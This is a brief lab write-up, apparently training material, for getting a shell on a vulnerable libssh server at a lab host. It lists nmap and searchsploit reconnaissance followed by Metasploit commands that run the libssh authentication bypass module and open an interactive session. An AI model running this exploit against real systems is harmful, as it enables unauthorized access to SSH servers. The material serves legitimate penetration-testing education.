# Vulnerable SSH server

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine running a vulnerable SSH server will be accessible at **demo.ine.local**.

**Objective:** Get a shell on the target by exploiting the vulnerable server using a suitable Metasploit module.

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (55).png" alt=""><figcaption></figcaption></figure>

```sh
searchsploit libssh
```

<figure><img src="../../../../.gitbook/assets/image (56).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use auxiliary/scanner/ssh/libssh_auth_bypass
set rhosts demo.ine.local
set SPAWN_PTY true
run
sessions -i
sessions -i 3
```
